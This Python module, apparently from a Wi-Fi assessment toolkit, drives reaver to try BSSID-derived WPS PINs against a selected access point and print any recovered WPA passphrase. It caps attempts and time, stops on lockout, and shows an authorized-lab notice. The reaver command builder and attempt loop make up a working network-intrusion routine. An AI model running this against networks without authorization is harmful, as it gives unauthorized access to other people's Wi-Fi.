"""WPS PIN runner built on the existing ``wifi.wps_pin`` helpers.

The runner is deliberately conservative: it caps both the number of PIN
attempts and total wall-clock time, stops at the first rate-limit signal, and
never writes a recovered PSK to the session log.
"""

from __future__ import annotations

import queue
import subprocess
import threading
import time

from rich import box
from rich.markup import escape as escape_markup
from rich.prompt import Confirm
from rich.table import Table

from adapters.system_tools import terminate_process
from app.services.runtime_helpers import require_selected_network
from app.ui import BORDER_STYLE
from wifi.playbook import MODULE_WPS, recommend_assessment
from wifi.wps_pin import parse_reaver_lockout, parse_reaver_progress, wps_pins_from_bssid

WPS_MAX_ATTEMPTS = 20
WPS_MAX_SECONDS = 600
WPS_ATTEMPT_TIMEOUT_SECONDS = 60
WPS_OUTPUT_QUEUE_MAX = 1000


def reaver_pin_command(
    interface: str,
    bssid: str,
    pin: str,
    *,
    timeout_seconds: int,
    channel: int | None = None,
) -> list[str]:
    """Build the reaver argv for one PIN attempt.

    ``-c`` pins the channel: without it reaver hops, so the channel the caller
    locked (and the target it selected) would not be the one being attacked.
    """
    command = ["reaver", "-i", str(interface), "-b", str(bssid)]
    if channel is not None and int(channel) > 0:
        command.extend(["-c", str(int(channel))])
    command.extend(["-p", str(pin), "-T", str(int(timeout_seconds)), "-vv"])
    return command


def attempt_plan(candidates, max_attempts: int) -> tuple[str, ...]:
    """Return at most ``max_attempts`` candidates in their original order."""
    limit = max(0, int(max_attempts))
    return tuple(candidates)[:limit]


def is_lockout(text: str) -> bool:
    """True when reaver output reports AP rate limiting."""
    return bool(parse_reaver_lockout(text).get("locked"))


def should_stop(elapsed: float, attempts: int, lockout) -> bool:
    """True once any hard cap or the lockout signal is reached."""
    return bool(lockout) or attempts >= WPS_MAX_ATTEMPTS or elapsed >= WPS_MAX_SECONDS


def _pump_output(process, output_queue: "queue.Queue[str]", finished: threading.Event) -> None:
    """Drain reaver stdout into a bounded queue so the TUI never blocks."""
    stream = getattr(process, "stdout", None)
    if stream is None:
        finished.set()
        return
    try:
        for line in iter(stream.readline, ""):
            while True:
                try:
                    output_queue.put_nowait(line)
                    break
                except queue.Full:
                    try:
                        output_queue.get_nowait()
                    except queue.Empty:
                        pass
    except (OSError, ValueError):
        return
    finally:
        try:
            stream.close()
        except (OSError, ValueError):
            pass
        finished.set()


def _show_candidates(app, bssid: str, plan: tuple[str, ...]) -> None:
    table = Table(
        title="[bold blue]WPS PIN candidates[/]",
        box=box.MINIMAL,
        border_style=BORDER_STYLE,
    )
    table.add_column("Rank", style="cyan", justify="right")
    table.add_column("BSSID", style="magenta")
    table.add_column("PIN", style="green")
    for index, pin in enumerate(plan, 1):
        table.add_row(str(index), escape_markup(bssid), pin)
    app.console.print(table)


def _run_pin_attempt(app, command: list[str], start_time: float) -> tuple[str, str]:
    """Run one attempt and return ``(status, detail)`` without logging secrets."""
    try:
        process = app.command_runner.popen(
            command,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
    except OSError as exc:
        app.console.print(f"[warning]reaver could not be started: {escape_markup(str(exc))}[/]")
        return "error", "reaver could not be started"
    if process is None:
        app.console.print("[warning]reaver could not be started.[/]")
        return "error", "reaver could not be started"

    output_queue: "queue.Queue[str]" = queue.Queue(maxsize=WPS_OUTPUT_QUEUE_MAX)
    finished = threading.Event()
    reader = threading.Thread(
        target=_pump_output,
        args=(process, output_queue, finished),
        daemon=True,
    )
    reader.start()

    status = "failed"
    detail = "no PSK recovered"
    try:
        while True:
            if time.monotonic() - start_time >= WPS_MAX_SECONDS:
                return "timeout", "wall-clock limit reached"

            try:
                line = output_queue.get(timeout=0.25)
            except queue.Empty:
                if finished.is_set() and process.poll() is not None:
                    break
                continue

            text = line.strip()
            if not text:
                continue

            lockout = parse_reaver_lockout(text)
            if lockout.get("locked"):
                wait_seconds = lockout.get("wait_seconds")
                if wait_seconds is None:
                    app.console.print("[warning]AP rate limiting detected; stopping.[/]")
                else:
                    app.console.print(
                        f"[warning]AP rate limiting detected; wait {wait_seconds} seconds "
                        "before trying again. Stopping.[/]"
                    )
                return "locked", str(lockout.get("message") or "AP rate limiting detected")

            progress = parse_reaver_progress(text)
            if progress.get("psk"):
                psk = progress["psk"]
                app.console.print(
                    f"[success]WPS PIN accepted; PSK recovered:[/] [bold]{escape_markup(psk)}[/]"
                )
                return "recovered", "WPS PIN accepted; PSK recovered (value not logged)"
    finally:
        terminate_process(process)
        reader.join(timeout=1.0)
    return status, detail


def run_wps_pin_runner(app) -> None:
    """Derive PIN candidates and try them against the selected WPS target."""
    record = require_selected_network(app)
    if not record:
        return
    bssid, network = record

    playbook = recommend_assessment(network)
    if not (bool(network.get("wps")) or playbook.module_id == MODULE_WPS):
        app.console.print("[bold red]Selected network does not have WPS enabled![/]")
        return

    if app.command_runner.which("reaver") is None:
        app.console.print(
            "[bold red]reaver is not installed. Install it with: sudo apt install reaver[/]"
        )
        return

    interface = app.interface_name
    try:
        monitor = app.wifi_adapter.is_monitor_mode(interface)
    except (OSError, RuntimeError) as exc:
        app.logger.warning(f"Adapter mode probe failed: {exc}")
        monitor = False
    if not monitor:
        app.console.print(
            f"[error]{interface} is not in monitor mode. Enable monitor mode before "
            "starting the WPS PIN module.[/]"
        )
        return

    try:
        channel = int(network.get("channel") or 0)
    except (TypeError, ValueError):
        channel = 0
    if channel <= 0:
        app.console.print("[error]Target channel is unknown; rescan before the WPS PIN run.[/]")
        return

    lock_result = app.command_runner.set_wireless_channel(interface, channel)
    if not getattr(lock_result, "ok", False) and not getattr(lock_result, "dry_run", False):
        app.console.print(
            f"[error]Could not lock {interface} to channel {channel}; WPS PIN run aborted.[/]"
        )
        return

    try:
        candidates = wps_pins_from_bssid(bssid)
    except ValueError as exc:
        app.console.print(f"[bold red]Invalid BSSID: {escape_markup(str(exc))}[/]")
        return

    plan = attempt_plan(candidates, WPS_MAX_ATTEMPTS)
    _show_candidates(app, bssid, plan)
    app.console.print(
        "[meta]Authorized lab use only. APs may rate-limit or lock WPS after a few "
        f"attempts; this run stops after {WPS_MAX_ATTEMPTS} attempts or "
        f"{WPS_MAX_SECONDS} seconds.[/]"
    )
    if not Confirm.ask("Start the bounded WPS PIN run?", default=False):
        return

    status = "failed"
    detail = "no PSK recovered"
    start_time = time.monotonic()
    attempts = 0
    try:
        for pin in plan:
            if should_stop(time.monotonic() - start_time, attempts, None):
                if time.monotonic() - start_time >= WPS_MAX_SECONDS:
                    status, detail = "timeout", "wall-clock limit reached"
                break
            remaining = WPS_MAX_SECONDS - (time.monotonic() - start_time)
            timeout_seconds = max(1, min(WPS_ATTEMPT_TIMEOUT_SECONDS, int(remaining)))
            command = reaver_pin_command(
                interface,
                bssid,
                pin,
                timeout_seconds=timeout_seconds,
                channel=channel,
            )
            attempts += 1
            status, detail = _run_pin_attempt(app, command, start_time)
            if status in {"recovered", "locked", "timeout", "error"}:
                break
    except KeyboardInterrupt:
        app.console.print("\n[bold yellow]WPS PIN run stopped by user.[/]")
        status, detail = "failed", "stopped by user"
    finally:
        recorder = getattr(app.logger, "record_result", None)
        if callable(recorder):
            recorder("wps_pin", bssid, status, detail)
        app.current_menu = "attack"
